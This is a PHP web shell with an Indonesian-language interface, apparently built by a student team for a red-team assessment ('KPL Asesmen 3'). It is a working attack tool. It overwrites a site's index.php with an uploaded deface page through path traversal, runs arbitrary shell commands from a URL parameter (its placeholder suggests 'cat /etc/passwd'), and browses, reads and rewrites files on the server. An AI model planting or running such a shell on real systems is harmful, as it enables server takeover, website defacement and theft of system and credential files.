<?php
/**
 * ╔══════════════════════════════════════╗
 * ║  ☠️ RED TEAM 2 — SHELL              ║
 * ║  Upload → Overwrite → Deface        ║
 * ║  KPL Asesmen 3 — Tim 2             ║
 * ╚══════════════════════════════════════╝
 */

// Upload + Overwrite langsung!
// Shell ada di folder uploads/, jadi target default = ../index.php (folder root)
if (!empty($_FILES['f']['tmp_name'])) {
    $target = !empty($_POST['t']) ? trim($_POST['t']) : '../index.php';
    // Cegah path absolut (keamanan ringan), tapi biarkan traversal ../ untuk naik folder
    if ($target === '' || $target[0] === '/') $target = '../index.php';
    $target = str_replace("\0", '', $target);
    $ok = @move_uploaded_file($_FILES['f']['tmp_name'], $target);
    $msg = $ok ? 'OVERWRITE BERHASIL!' : 'GAGAL!';
    $msg2 = $ok ? ('<b>'.htmlspecialchars($target).'</b> telah ditimpa — buka homepage sekarang!') : 'Periksa permission folder / path target.';
}

// Command execution
$cmdOut = '';
if (!empty($_GET['x'])) {
    $c = $_GET['x'];
    if (function_exists('shell_exec'))      $cmdOut = shell_exec($c . ' 2>&1');
    elseif (function_exists('exec'))        { exec($c . ' 2>&1', $a); $cmdOut = implode("\n", $a); }
    elseif (function_exists('system'))      { ob_start(); system($c . ' 2>&1'); $cmdOut = ob_get_clean(); }
    elseif (function_exists('passthru'))    { ob_start(); passthru($c . ' 2>&1'); $cmdOut = ob_get_clean(); }
}

// File browser
$d = !empty($_GET['d']) ? $_GET['d'] : '.';
$d = realpath($d) ?: '.';
$files = is_dir($d) ? array_diff(scandir($d), ['.']) : [];
sort($files);

// File editor
$editCont = ''; $editTarget = '';
if (!empty($_POST['save']) && !empty($_FILES['edit_file']['tmp_name'])) {
    move_uploaded_file($_FILES['edit_file']['tmp_name'], $_POST['edit_path']);
}
if (!empty($_GET['e'])) {
    $editTarget = $_GET['e'];
    $editCont = is_file($editTarget) ? file_get_contents($editTarget) : '';
    if (!empty($_POST['save']) && !empty($_POST['c'])) {
        file_put_contents($editTarget, $_POST['c']);
        $editCont = $_POST['c'];
    }
}
?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>RED TEAM 2 — SHELL</title>
<style>
  :root {
    --bg: #080808;
    --fg: #33ff33;
    --red: #ff2244;
    --dim: #1a1a1a;
    --accent: #0ff;
    --muted: #555;
    --glow: 0 0 10px;
  }
  *{margin:0;padding:0;box-sizing:border-box}
  body{
    background:var(--bg);
    color:var(--fg);
    font-family:"SF Mono","Fira Code","JetBrains Mono","Courier New",monospace;
    font-size:13px;
    line-height:1.5;
    min-height:100vh;
    overflow-x:hidden;
  }
  body::before {
    content:'';
    position:fixed;inset:0;
    background:repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(51,255,51,.012) 2px, rgba(51,255,51,.012) 4px);
    pointer-events:none;z-index:999;
  }
  .header {
    background:#0d0d0d;
    border-bottom:2px solid var(--red);
    padding:12px 20px;
    display:flex;align-items:center;gap:12px;
    position:sticky;top:0;z-index:10;
  }
  .header .logo {
    font-size:18px;font-weight:900;color:var(--red);
    text-shadow:var(--glow) var(--red);
    letter-spacing:1px;
  }
  .header .info {
    margin-left:auto;
    font-size:11px;color:var(--muted);
  }
  .container {
    max-width:1000px;margin:0 auto;padding:16px;
    display:grid;grid-template-columns:1fr 1fr;gap:14px;
  }
  .panel {
    background:var(--dim);
    border:1px solid #222;
    border-radius:6px;
    overflow:hidden;
  }
  .panel-header {
    background:#111;
    padding:10px 14px;
    font-size:11px;font-weight:700;letter-spacing:2px;
    text-transform:uppercase;
    border-bottom:1px solid #222;
    display:flex;justify-content:space-between;align-items:center;
  }
  .panel-header.red { color:var(--red); border-color:var(--red); }
  .panel-header.green { color:var(--fg); }
  .panel-header.cyan { color:var(--accent); }
  .panel-body { padding:12px 14px; }
  
  /* Deface panel — full width */
  .deface-panel { grid-column:1/-1; border-color:var(--red); }
  .deface-panel .panel-header { color:var(--red); border-color:var(--red); }
  
  input,select,textarea,button {
    background:#0d0d0d;
    border:1px solid #333;
    color:var(--fg);
    padding:8px 10px;
    font-family:inherit;
    font-size:12px;
    border-radius:4px;
    transition:all .15s;
  }
  input:focus,textarea:focus {
    outline:none;
    border-color:var(--red);
    box-shadow:0 0 0 3px rgba(255,34,68,.15);
  }
  input[type="file"] {
    width:100%;padding:7px 8px;cursor:pointer;
  }
  input[type="file"]::file-selector-button {
    background:var(--red);color:#fff;border:0;
    padding:5px 12px;border-radius:3px;cursor:pointer;
    font-family:inherit;font-size:11px;font-weight:700;
  }
  button, .btn {
    background:var(--red);
    color:#fff;
    border:none;
    padding:8px 20px;
    border-radius:4px;
    cursor:pointer;
    font-family:inherit;
    font-size:12px;
    font-weight:700;
    letter-spacing:1px;
    transition:all .15s;
  }
  button:hover,.btn:hover {
    background:#ff3355;
    box-shadow:0 0 15px rgba(255,34,68,.4);
  }
  button.btn-sm {
    padding:4px 10px;font-size:11px;
  }
  
  .status-msg {
    margin-top:8px;padding:10px 14px;border-radius:4px;
    font-size:12px;font-weight:700;
  }
  .status-ok {
    background:rgba(51,255,51,.08);
    border:1px solid rgba(51,255,51,.3);
    color:var(--fg);
  }
  .status-err {
    background:rgba(255,34,68,.08);
    border:1px solid rgba(255,34,68,.3);
    color:var(--red);
  }
  
  .cmd-output {
    background:#000;
    border:1px solid #222;
    border-radius:4px;
    padding:12px 14px;
    margin-top:10px;
    max-height:350px;
    overflow-y:auto;
    white-space:pre-wrap;
    word-break:break-all;
    font-size:12px;
    color:#ccc;
  }
  
  .file-list {
    max-height:400px;overflow-y:auto;
  }
  .file-row {
    display:flex;justify-content:space-between;
    padding:5px 0;border-bottom:1px solid #1a1a1a;
    font-size:12px;transition:background .1s;
  }
  .file-row:hover { background:#111;border-color:#222; }
  .file-row a { color:var(--fg);text-decoration:none; }
  .file-row a:hover { color:var(--red); }
  .file-row a.dir { color:var(--accent); }
  .file-row .size { color:var(--muted);font-size:11px; }
  
  .form-row { margin-bottom:10px; }
  .form-row label { display:block;margin-bottom:4px;font-size:11px;color:var(--muted);letter-spacing:1px; }
  
  textarea {
    width:100%;min-height:400px;max-height:600px;
    resize:vertical;background:#000;
    font-size:12px;line-height:1.4;
  }
  
  .grid-2 { display:grid;grid-template-columns:1fr 1fr;gap:10px; }
  
  .blink { animation:blink .8s steps(2) infinite; }
  @keyframes blink { 50%{opacity:0} }
  
  .tag {
    display:inline-block;padding:2px 8px;border-radius:3px;
    font-size:10px;font-weight:700;letter-spacing:1px;
  }
  .tag-red { background:var(--red);color:#fff; }
  .tag-green { background:#0a3;color:#fff; }
  
  .breadcrumb { margin-bottom:10px;font-size:11px;color:var(--accent);word-break:break-all; }
  
  @media (max-width:768px) {
    .container { grid-template-columns:1fr; }
    .header { flex-wrap:wrap; }
  }
</style>
</head>
<body>

<!-- HEADER -->
<div class="header">
  <div class="logo">☠️ RED<span style="color:var(--fg)">_</span>TEAM<span style="color:var(--fg)">_</span>2</div>
  <span style="font-size:10px;color:var(--muted);">PHP <?=phpversion()?></span>
  <span class="info"><?=date('H:i:s')?> | KPL Asesmen 3</span>
</div>

<div class="container">

  <!-- ========================================================== -->
  <!-- DEFACE PANEL — Upload + Overwrite index.php               -->
  <!-- ========================================================== -->
  <div class="panel deface-panel">
    <div class="panel-header red">
      <span>💀 DEFACE: UPLOAD &amp; OVERWRITE</span>
      <span class="tag tag-red">PRIMARY</span>
    </div>
    <div class="panel-body">
      <form method="POST" enctype="multipart/form-data">
        <div class="grid-2">
          <div class="form-row">
            <label>📁 PILIH FILE DEFACE</label>
            <input type="file" name="f" required>
            <div style="font-size:10px;color:var(--muted);margin-top:4px;">
              Upload <b>deface_page.html</b> — akan otomatis overwrite target
            </div>
          </div>
          <div class="form-row">
            <label>🎯 TARGET FILE (default: ../index.php)</label>
            <input type="text" name="t" value="../index.php" placeholder="../index.php">
            <div style="font-size:10px;color:var(--muted);margin-top:4px;">
              Shell ada di <b>uploads/</b>, jadi default <b>../index.php</b> = halaman utama
            </div>
          </div>
        </div>
        <button type="submit" style="margin-top:10px;">⚠️ OVERWRITE SEKARANG</button>
      </form>
      <?php if(!empty($msg)): ?>
      <div class="status-msg <?=$ok?'status-ok':'status-err'?>">
        <?=$ok?'✅':'❌'?> <?=$msg?><br>
        <?=$msg2?>
        <?php if($ok): ?>
          <br><a href="/" target="_blank" style="color:var(--accent);text-decoration:underline;">→ BUKA HOMEPAGE ←</a>
        <?php endif; ?>
      </div>
      <?php endif; ?>
    </div>
  </div>

  <!-- ========================================================== -->
  <!-- COMMAND EXECUTION                                          -->
  <!-- ========================================================== -->
  <div class="panel">
    <div class="panel-header green">
      <span>⌨️ COMMAND LINE</span>
      <span class="tag tag-green">EXEC</span>
    </div>
    <div class="panel-body">
      <form method="GET">
        <div style="display:flex;gap:8px;">
          <span style="color:var(--fg);align-self:center;font-size:14px;">$</span>
          <input type="text" name="x" placeholder="whoami; ls -la; cat /etc/passwd" style="flex:1" value="<?=htmlspecialchars($_GET['x']??'')?>" autofocus>
          <button type="submit">RUN</button>
        </div>
      </form>
      <?php if($cmdOut!==''): ?>
      <div class="cmd-output"><?=htmlspecialchars($cmdOut)?></div>
      <?php endif; ?>
    </div>
  </div>

  <!-- ========================================================== -->
  <!-- FILE BROWSER                                                -->
  <!-- ========================================================== -->
  <div class="panel">
    <div class="panel-header cyan">
      <span>📂 FILE BROWSER</span>
      <a href="?d=." style="color:var(--accent);font-size:11px;">🔄</a>
    </div>
    <div class="panel-body">
      <div class="breadcrumb">📁 <?=htmlspecialchars($d)?></div>
      <div class="file-list">
        <?php foreach($files as $fname): 
          $fp = $d.'/'.$fname; $isD = is_dir($fp);
          $icon = $isD ? '📁' : '📄';
          $link = $isD ? "?d=".urlencode($fp) : "?e=".urlencode($fp);
          $cl = $isD ? 'dir' : '';
          $sz = $isD ? '' : '<span class="size">'.humanSize(filesize($fp)).'</span>';
        ?>
        <div class="file-row">
          <span><?=$icon?> <a class="<?=$cl?>" href="<?=$link?>"><?=htmlspecialchars($fname)?></a><?=$isD?'/':''?> <?=$sz?></span>
          <?php if(!$isD): ?>
          <span>
            <a href="?e=<?=urlencode($fp)?>" title="Edit">✏️</a>
          </span>
          <?php endif; ?>
        </div>
        <?php endforeach; ?>
        <?php if(empty($files)): ?>
        <div style="color:var(--muted);padding:10px;">(empty)</div>
        <?php endif; ?>
      </div>
    </div>
  </div>

  <!-- ========================================================== -->
  <!-- FILE EDITOR                                                 -->
  <!-- ========================================================== -->
  <?php if($editTarget): ?>
  <div class="panel" style="grid-column:1/-1;">
    <div class="panel-header red">
      <span>✏️ EDITING: <?=htmlspecialchars($editTarget)?></span>
      <span class="tag tag-red">EDIT</span>
    </div>
    <div class="panel-body">
      <form method="POST">
        <input type="hidden" name="e_path" value="<?=htmlspecialchars($editTarget)?>">
        <textarea name="c"><?=htmlspecialchars($editCont)?></textarea>
        <div style="margin-top:10px;display:flex;gap:10px;">
          <button type="submit" name="save" value="1">💾 SAVE</button>
          <a href="?d=<?=urlencode(dirname($editTarget))?>" class="btn" style="background:#333;display:inline-block;text-decoration:none;padding:8px 14px;border-radius:4px;">CANCEL</a>
        </div>
      </form>
    </div>
  </div>
  <?php endif; ?>

</div>

<!-- FOOTER -->
<div style="text-align:center;padding:20px;font-size:10px;color:var(--muted);border-top:1px solid #1a1a1a;margin-top:20px;">
  ☠️ RED TEAM 2 &mdash; KPL Asesmen 3 &mdash; Tim 2 &mdash; <?=date('Y-m-d H:i:s')?>
  | <?=php_uname()?>
</div>

</body>
</html>
<?php
function humanSize($b) {
    if ($b >= 1_073_741_824) return round($b/1_073_741_824,1).' GB';
    if ($b >= 1_048_576)     return round($b/1_048_576,1).' MB';
    if ($b >= 1_024)         return round($b/1_024,1).' KB';
    return $b.' B';
}
